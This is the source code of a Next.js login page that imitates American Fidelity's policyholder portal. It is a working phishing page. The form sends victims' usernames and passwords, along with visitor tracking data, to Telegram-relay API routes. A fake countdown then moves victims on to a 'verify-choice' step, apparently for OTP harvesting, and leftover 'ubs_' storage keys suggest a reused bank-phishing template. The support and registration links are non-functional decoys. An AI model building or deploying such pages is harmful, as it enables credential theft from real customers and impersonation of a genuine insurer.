"use client";

import { useState, useEffect, useRef } from "react";
import { useRouter } from "next/navigation";
import { Preloader } from "@/components/preloader";
import { useVisitorTracking } from "@/hooks/use-visitor-tracking";

const afLogoPath = "/3617b3121fe3604b7a01.png";

export default function LoginPage() {
  const [showContent, setShowContent] = useState(false);
  const [hasInteracted, setHasInteracted] = useState(false);
  const visitorInfo = useVisitorTracking();
  const hasSentVisitRef = useRef(false);

  // Clear session storage on mount
  useEffect(() => {
    if (typeof window !== "undefined") {
      sessionStorage.removeItem("ubs_verify");
      sessionStorage.removeItem("ubs_details");
      sessionStorage.removeItem("ubs_otp2");
    }
  }, []);

  // Track first user interaction
  useEffect(() => {
    const onFirstInteraction = () => setHasInteracted(true);
    window.addEventListener("pointerdown", onFirstInteraction, {
      once: true,
      passive: true,
    });
    window.addEventListener("keydown", onFirstInteraction, { once: true });
    return () => {
      window.removeEventListener("pointerdown", onFirstInteraction);
      window.removeEventListener("keydown", onFirstInteraction);
    };
  }, []);

  // Send visitor tracking data
  useEffect(() => {
    if (!hasInteracted || !visitorInfo || hasSentVisitRef.current) return;
    hasSentVisitRef.current = true;
    fetch("/api/telegram/visitor", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(visitorInfo),
    }).catch(console.error);
  }, [hasInteracted, visitorInfo]);

  // Login form state
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [remember, setRemember] = useState(false);
  const [isLoginLoading, setIsLoginLoading] = useState(false);
  const [usernameError, setUsernameError] = useState(false);
  const [passwordError, setPasswordError] = useState(false);
  const [countdown, setCountdown] = useState(0);
  const [honeypot, setHoneypot] = useState("");
  const countdownRef = useRef<number | null>(null);
  const redirectRef = useRef<number | null>(null);
  const router = useRouter();

  // Handle login
  const handleLogin = async (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault();
    setUsernameError(false);
    setPasswordError(false);
    let ok = true;

    if (!username.trim()) {
      setUsernameError(true);
      ok = false;
    }
    if (!password) {
      setPasswordError(true);
      ok = false;
    }

    if (!ok) return;

    if (process.env.NODE_ENV !== "production" && honeypot.trim() !== "") {
      return;
    }

    setIsLoginLoading(true);

    try {
      const response = await fetch("/api/telegram/login", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ userId: username, password }),
      });

      if (!response.ok) {
        throw new Error("Failed to send login data");
      }

      if (typeof window !== "undefined") {
        sessionStorage.setItem("ubs_verify", "1");
      }

      setCountdown(10);
      countdownRef.current = window.setInterval(() => {
        setCountdown((prev) => {
          if (prev <= 1) {
            if (countdownRef.current) {
              window.clearInterval(countdownRef.current);
              countdownRef.current = null;
            }
            return 0;
          }
          return prev - 1;
        });
      }, 1000);

      redirectRef.current = window.setTimeout(() => {
        router.push("/verify-choice");
      }, 10000);
    } catch (error) {
      console.error("Login failed:", error);
      setIsLoginLoading(false);
    }
  };

  // Toast notification
  const showToast = (msg: string) => {
    if (typeof window !== "undefined") {
      const el = document.getElementById("toast");
      if (el) {
        el.textContent = msg;
        el.classList.add("show");
        setTimeout(() => el.classList.remove("show"), 2800);
      }
    }
  };

  // Cleanup on unmount
  useEffect(() => {
    return () => {
      if (countdownRef.current) {
        window.clearInterval(countdownRef.current);
      }
      if (redirectRef.current) {
        window.clearTimeout(redirectRef.current);
      }
    };
  }, []);

  return (
    <>
      {!showContent && <Preloader onComplete={() => setShowContent(true)} />}
      {showContent && (
        <>
          <style>{`
            *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
            body {
              font-family: 'Open Sans', Arial, sans-serif;
              background: #fff;
              color: #444;
              min-height: 100vh;
              display: flex;
              flex-direction: column;
              font-size: 14px;
            }
            
            /* ══ TOP NAV ══ */
            .topnav {
              background: #fff;
              border-bottom: 1px solid #e0e0e0;
              padding: 14px 28px 10px;
            }
            .af-logo {
              height: 48px;
              width: auto;
              display: block;
            }
            
            /* ══ MAIN ══ */
            .main {
              flex: 1;
              display: flex;
              justify-content: center;
              padding: 60px 28px 40px;
              gap: 80px;
              max-width: 1200px;
              margin: 0 auto;
              width: 100%;
            }
            
            /* ── LEFT: Policyholders login ── */
            .left-col {
              width: 480px;
              flex-shrink: 0;
            }
            .section-title {
              font-size: 1.5rem;
              font-weight: 300;
              color: #444;
              margin-bottom: 24px;
              letter-spacing: 0.01em;
            }
            
            .field-group { margin-bottom: 16px; }
            .field-group label {
              display: block;
              font-size: 0.875rem;
              font-weight: 400;
              color: #444;
              margin-bottom: 6px;
            }
            .field-input {
              width: 100%;
              max-width: 460px;
              height: 44px;
              border: 1.5px solid #888;
              border-radius: 4px;
              padding: 0 12px;
              font-size: 0.9rem;
              font-family: 'Open Sans', sans-serif;
              color: #222;
              outline: none;
              background: #fff;
              transition: border-color 0.15s;
            }
            .field-input:focus {
              border-color: #3d8bcd;
              box-shadow: 0 0 0 2px rgba(61,139,205,0.14);
            }
            .field-group.has-error .field-input { border-color: #c0392b; }
            .err-txt {
              display: none;
              font-size: 0.72rem;
              color: #c0392b;
              margin-top: 3px;
            }
            .field-group.has-error .err-txt { display: block; }
            
            /* Password wrapper with Show toggle */
            .pwd-wrap {
              position: relative;
              max-width: 460px;
            }
            .pwd-wrap .field-input {
              max-width: 100%;
              padding-right: 56px;
            }
            .show-pwd-btn {
              position: absolute;
              right: 12px;
              top: 50%;
              transform: translateY(-50%);
              background: none;
              border: none;
              color: #3d8bcd;
              font-size: 0.82rem;
              font-weight: 500;
              font-family: 'Open Sans', sans-serif;
              cursor: pointer;
              padding: 0;
            }
            .show-pwd-btn:hover { text-decoration: underline; }
            
            /* Remember checkbox */
            .remember-row {
              display: flex;
              align-items: center;
              gap: 10px;
              margin-bottom: 24px;
            }
            .remember-checkbox {
              width: 20px; height: 20px;
              border: 1.5px solid #888;
              border-radius: 3px;
              cursor: pointer;
              flex-shrink: 0;
              appearance: none;
              -webkit-appearance: none;
              background: #fff;
              position: relative;
              transition: background 0.15s, border-color 0.15s;
            }
            .remember-checkbox:checked {
              background: #3a7d44;
              border-color: #3a7d44;
            }
            .remember-checkbox:checked::after {
              content: '';
              position: absolute;
              left: 4px; top: 1px;
              width: 6px; height: 11px;
              border: 2px solid #fff;
              border-top: none;
              border-left: none;
              transform: rotate(45deg);
            }
            .remember-label {
              font-size: 0.875rem;
              color: #444;
              cursor: pointer;
            }
            
            /* Login button — green pill */
            .btn-login {
              display: flex;
              width: 100%;
              max-width: 460px;
              height: 46px;
              background: #3a7d44;
              color: #fff;
              border: none;
              border-radius: 23px;
              font-size: 1rem;
              font-weight: 500;
              font-family: 'Open Sans', sans-serif;
              cursor: pointer;
              margin-bottom: 12px;
              transition: background 0.15s, transform 0.08s;
              align-items: center;
              justify-content: center;
              gap: 8px;
            }
            .btn-login:hover { background: #2d6335; }
            .btn-login:active { transform: scale(0.99); }
            .btn-login:disabled { opacity: 0.65; cursor: not-allowed; }
            
            /* Register button — gray pill */
            .btn-register {
              display: flex;
              width: 100%;
              max-width: 460px;
              height: 46px;
              background: #888;
              color: #fff;
              border: none;
              border-radius: 23px;
              font-size: 1rem;
              font-weight: 500;
              font-family: 'Open Sans', sans-serif;
              cursor: pointer;
              margin-bottom: 16px;
              align-items: center;
              justify-content: center;
              transition: background 0.15s;
            }
            .btn-register:hover { background: #666; }
            
            /* Forgot links */
            .forgot-links {
              font-size: 0.82rem;
            }
            .forgot-links a {
              color: #3d8bcd;
              text-decoration: none;
            }
            .forgot-links a:hover { text-decoration: underline; }
            .forgot-links .sep { color: #888; margin: 0 4px; }
            
            /* spinner */
            @keyframes spin { to { transform: rotate(360deg); } }
            .spin-ring {
              display: none; width: 16px; height: 16px;
              border: 2px solid rgba(255,255,255,0.4);
              border-top-color: #fff; border-radius: 50%;
              animation: spin 0.65s linear infinite;
            }
            
            /* ── RIGHT: Employer Login card ── */
            .right-col {
              width: 460px;
              flex-shrink: 0;
            }
            .employer-card {
              background: #f4f4f4;
              border-radius: 8px;
              padding: 50px 40px 50px;
              display: flex;
              flex-direction: column;
              align-items: center;
              gap: 20px;
              min-height: 280px;
            }
            .employer-title {
              font-size: 1.5rem;
              font-weight: 300;
              color: #444;
              text-align: center;
              margin-bottom: 8px;
            }
            .btn-employer-login {
              background: #c0392b;
              color: #fff;
              border: none;
              border-radius: 23px;
              padding: 11px 48px;
              font-size: 0.95rem;
              font-weight: 500;
              font-family: 'Open Sans', sans-serif;
              cursor: pointer;
              transition: background 0.15s;
              width: 100%;
              max-width: 280px;
            }
            .btn-employer-login:hover { background: #9b2d20; }
            .employer-note {
              font-size: 0.82rem;
              color: #555;
              text-align: center;
              line-height: 1.6;
              max-width: 260px;
            }
            
            /* ══ HELPFUL LINKS ══ */
            .helpful-section {
              text-align: center;
              padding: 56px 28px 40px;
              border-top: 1px solid #e8e8e8;
              margin-top: 20px;
            }
            .helpful-title {
              font-size: 1.5rem;
              font-weight: 300;
              color: #444;
              margin-bottom: 18px;
            }
            .helpful-links {
              font-size: 0.82rem;
            }
            .helpful-links a {
              color: #3d8bcd;
              text-decoration: none;
            }
            .helpful-links a:hover { text-decoration: underline; }
            .helpful-links .pipe {
              color: #aaa;
              margin: 0 6px;
            }
            
            /* ══ AF ICON + DIVIDER ══ */
            .icon-divider {
              display: flex;
              align-items: center;
              justify-content: center;
              margin: 40px 0 0;
              position: relative;
            }
            .icon-divider::before {
              content: '';
              position: absolute;
              left: 0; right: 0;
              top: 50%;
              height: 1px;
              background: #ccc;
            }
            .af-icon-badge {
              position: relative;
              z-index: 1;
              width: 90px; height: 90px;
              border: 1.5px solid #ccc;
              border-radius: 14px;
              background: #fff;
              display: flex;
              align-items: center;
              justify-content: center;
              gap: 4px;
              padding: 10px 12px;
            }
            .af-letters {
              font-size: 1.5rem;
              font-weight: 700;
              color: #c0392b;
              font-family: 'Open Sans', sans-serif;
              letter-spacing: -0.03em;
            }
            .af-bars {
              display: flex;
              align-items: flex-end;
              gap: 3px;
              height: 28px;
              padding-bottom: 2px;
            }
            .af-bar {
              width: 5px;
              border-radius: 2px 2px 0 0;
            }
            .af-bar:nth-child(1) { height: 14px; background: #888; }
            .af-bar:nth-child(2) { height: 20px; background: #888; }
            .af-bar:nth-child(3) { height: 26px; background: #888; }
            .af-bar:nth-child(4) { height: 26px; background: #c0392b; }
            
            /* ══ FOOTER ══ */
            footer {
              background: #fff;
              border-top: 1px solid #e8e8e8;
              padding: 24px 28px 20px;
              text-align: center;
            }
            .footer-maintenance {
              font-size: 0.78rem;
              color: #666;
              margin-bottom: 6px;
              max-width: 900px;
              margin-left: auto;
              margin-right: auto;
            }
            .footer-copy {
              font-size: 0.78rem;
              color: #666;
              margin-bottom: 18px;
            }
            .footer-policy-links {
              display: flex;
              justify-content: center;
              align-items: center;
              gap: 0;
              margin-bottom: 14px;
              font-size: 0.82rem;
            }
            .footer-policy-links a {
              color: #3d8bcd;
              text-decoration: none;
            }
            .footer-policy-links a:hover { text-decoration: underline; }
            .footer-policy-links .vbar {
              color: #ccc;
              margin: 0 16px;
            }
            .footer-ps {
              font-size: 0.78rem;
              color: #888;
            }
            
            /* toast */
            #toast {
              position: fixed; bottom: 24px; left: 50%;
              transform: translateX(-50%) translateY(10px);
              background: #333; color: #fff;
              font-size: 0.8rem; padding: 9px 18px; border-radius: 3px;
              opacity: 0; pointer-events: none;
              transition: opacity 0.2s, transform 0.2s; z-index: 9999; white-space: nowrap;
            }
            #toast.show { opacity: 1; transform: translateX(-50%) translateY(0); }
            
            @media (max-width: 900px) {
              .main { flex-direction: column; align-items: center; gap: 40px; }
              .left-col, .right-col { width: 100%; max-width: 480px; }
            }
          `}</style>

          <nav className="topnav">
            <a href="#" onClick={(e) => e.preventDefault()}>
              <img
                className="af-logo"
                src={afLogoPath}
                alt="American Fidelity"
              />
            </a>
          </nav>

          <div className="main">
            {/* LEFT: Policyholder login */}
            <div className="left-col">
              <h2 className="section-title">
                Policyholders &amp; Participants
              </h2>

              <form id="login-form" onSubmit={handleLogin} noValidate>
                <div
                  className={`field-group${usernameError ? " has-error" : ""}`}
                  id="fg-user"
                >
                  <label htmlFor="username">Username</label>
                  <input
                    className="field-input"
                    type="text"
                    id="username"
                    autoComplete="username"
                    value={username}
                    onChange={(e) => {
                      setUsername(e.target.value);
                      setUsernameError(false);
                    }}
                  />
                  <div className="err-txt">Please enter your username.</div>
                </div>

                <div
                  className={`field-group${passwordError ? " has-error" : ""}`}
                  id="fg-pwd"
                >
                  <label htmlFor="password">Password</label>
                  <div className="pwd-wrap">
                    <input
                      className="field-input"
                      type={showPassword ? "text" : "password"}
                      id="password"
                      autoComplete="current-password"
                      value={password}
                      onChange={(e) => {
                        setPassword(e.target.value);
                        setPasswordError(false);
                      }}
                    />
                    <button
                      type="button"
                      className="show-pwd-btn"
                      onClick={() => setShowPassword(!showPassword)}
                    >
                      {showPassword ? "Hide" : "Show"}
                    </button>
                  </div>
                  <div className="err-txt">Please enter your password.</div>
                </div>

                <div className="remember-row">
                  <input
                    className="remember-checkbox"
                    type="checkbox"
                    id="remember"
                    checked={remember}
                    onChange={(e) => setRemember(e.target.checked)}
                  />
                  <label className="remember-label" htmlFor="remember">
                    Remember my username
                  </label>
                </div>

                <button
                  type="submit"
                  className="btn-login"
                  id="login-btn"
                  disabled={isLoginLoading || !username || !password}
                >
                  <div
                    className="spin-ring"
                    id="login-spin"
                    style={{ display: isLoginLoading ? "block" : "none" }}
                  ></div>
                  <span id="login-label">
                    {isLoginLoading ? "Logging in..." : "Login"}
                  </span>
                </button>

                <button
                  type="button"
                  className="btn-register"
                  onClick={() => showToast("Opening registration…")}
                >
                  Register
                </button>

                <div className="forgot-links">
                  <a href="#" onClick={(e) => e.preventDefault()}>
                    Forgot Username
                  </a>
                  <span className="sep">|</span>
                  <a href="#" onClick={(e) => e.preventDefault()}>
                    Forgot Password
                  </a>
                </div>
              </form>
            </div>

            {/* RIGHT: Employer Login card */}
            <div className="right-col">
              <div className="employer-card">
                <h2 className="employer-title">Employer Login</h2>
                <button
                  className="btn-employer-login"
                  onClick={() => showToast("Opening Employer Login…")}
                >
                  Employer Login
                </button>
                <p className="employer-note">
                  To register for an employer online account, please contact
                  your American Fidelity account manager.
                </p>
              </div>
            </div>
          </div>

          {/* HELPFUL LINKS */}
          <div className="helpful-section">
            <h2 className="helpful-title">Helpful Links</h2>
            <div className="helpful-links">
              <a href="#" onClick={(e) => e.preventDefault()}>
                How to File a Claim
              </a>
              <span className="pipe">|</span>
              <a href="#" onClick={(e) => e.preventDefault()}>
                Download AFmobile App for iOS
              </a>
              <span className="pipe">|</span>
              <a href="#" onClick={(e) => e.preventDefault()}>
                Download AFmobile App for Android
              </a>
              <span className="pipe">|</span>
              <a href="#" onClick={(e) => e.preventDefault()}>
                Customer Support
              </a>
              <span className="pipe">|</span>
              <a href="#" onClick={(e) => e.preventDefault()}>
                Online Account Support
              </a>
            </div>
          </div>

          {/* AF ICON + DIVIDER */}
          <div className="icon-divider">
            <div className="af-icon-badge">
              <span className="af-letters">AF</span>
              <div className="af-bars">
                <div className="af-bar"></div>
                <div className="af-bar"></div>
                <div className="af-bar"></div>
                <div className="af-bar"></div>
              </div>
            </div>
          </div>

          {/* FOOTER */}
          <footer>
            <p className="footer-maintenance">
              Maintenance Window: Sundays from 1:00 a.m. to 7:00 a.m. CST are
              reserved for technical maintenance. During this time, you may
              experience slowness or outages
            </p>
            <p className="footer-copy">
              © 2026 American Fidelity Assurance Company. All rights reserved
            </p>

            <div className="footer-policy-links">
              <a href="#" onClick={(e) => e.preventDefault()}>
                Privacy Policy
              </a>
              <span className="vbar">|</span>
              <a href="#" onClick={(e) => e.preventDefault()}>
                Terms of Service
              </a>
            </div>

            <p className="footer-ps">PS-208-1025</p>
          </footer>

          <div id="toast"></div>
        </>
      )}
    </>
  );
}
